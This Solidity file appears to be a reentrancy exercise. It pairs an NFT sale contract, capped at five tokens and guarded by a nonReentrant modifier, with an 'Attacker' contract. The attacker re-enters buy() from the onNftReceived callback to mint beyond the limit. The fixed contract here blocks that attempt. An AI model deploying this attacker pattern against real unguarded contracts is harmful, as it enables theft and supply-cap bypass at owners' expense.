// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;


interface NftReceiver {
    function onNftReceived(address from, uint256 tokenId)
        external
        returns (bool);
}

contract NftSaleFixed {
    string public constant name = "Totally Capped NFT";
    string public constant symbol = "TCN";
    uint256 public totalSupply;
    uint256 public constant price = 100 gwei;
    mapping(uint256 => address) public ownerOf;
    event Transfer(address indexed from, address indexed to, uint256 indexed tokenId);
    event Mint(address indexed owner, uint256 indexed tokenId);

    bool private locked;

    modifier nonReentrant() {
        require(!locked, "reentrant call");
        locked = true;
        _;
        locked = false;
    }

    function transfer(address to, uint256 tokenId) external {
        require(ownerOf[tokenId] == msg.sender, "token is not owned");
        require(to != address(0), "invalid destination");
        ownerOf[tokenId] = to;
        emit Transfer(msg.sender, to, tokenId);
        if (to.code.length > 0) {
            require(NftReceiver(to).onNftReceived(msg.sender, tokenId),
                "NFT Rejected by receiver");
        }
    }

    function buy(uint256 mintCount) external payable nonReentrant {
        require(totalSupply < 5, "cap already reached");
        require(mintCount > 0 && mintCount <= 2, "invalid mint count");
        require(totalSupply + mintCount <= 5, "exceeds NFT supply");
        require(price * mintCount == msg.value, "incorrect value");
        for (uint256 i = 0; i < mintCount; i++) {
            _mint(msg.sender, totalSupply);
        }
    }

    function _mint(address to, uint256 tokenId) private {
        require(ownerOf[tokenId] == address(0), "token already minted");
        ownerOf[tokenId] = to;
        totalSupply++;
        if (to.code.length > 0) {
            require(NftReceiver(to).onNftReceived(address(0), tokenId),
                "NFT Rejected by receiver");
        }
        emit Mint(to, tokenId);
    }
}

interface INftSale {
    function buy(uint256 n) external payable;
    function totalSupply() external view returns (uint256);
}

contract Attacker is NftReceiver {
    INftSale public target;
    bool public attacking;

    constructor(address t) {
        target = INftSale(t);
    }

    function attack() external payable {
        require(msg.value >= 900 gwei, "need 900 gwei");
        attacking = true;
        target.buy{value: 200 gwei}(2);
        attacking = false;
    }

    function onNftReceived(address, uint256)
        external
        override
        returns (bool)
    {
        require(msg.sender == address(target), "unexpected sender");
        if (attacking) {
            uint256 s = target.totalSupply();
            if (s <= 3) {
                target.buy{value: 200 gwei}(2);
            } else if (s == 4) {
                target.buy{value: 100 gwei}(1);
            }
        }
        return true;
    }
}
